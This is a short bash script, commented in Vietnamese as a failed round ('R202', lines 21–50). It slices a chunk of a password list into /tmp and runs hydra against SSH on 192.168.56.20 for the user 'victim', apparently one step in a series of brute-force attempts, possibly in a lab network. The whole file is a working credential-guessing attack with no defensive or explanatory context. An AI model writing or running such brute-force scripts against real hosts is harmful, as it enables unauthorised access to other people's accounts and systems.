#!/bin/bash
# R202 — dòng 21-50, thất bại
sed -n '21,50p' ~/pass.txt > /tmp/pass_r7.txt
hydra -l victim -P /tmp/pass_r7.txt -t 4 -s 22 ssh://192.168.56.20
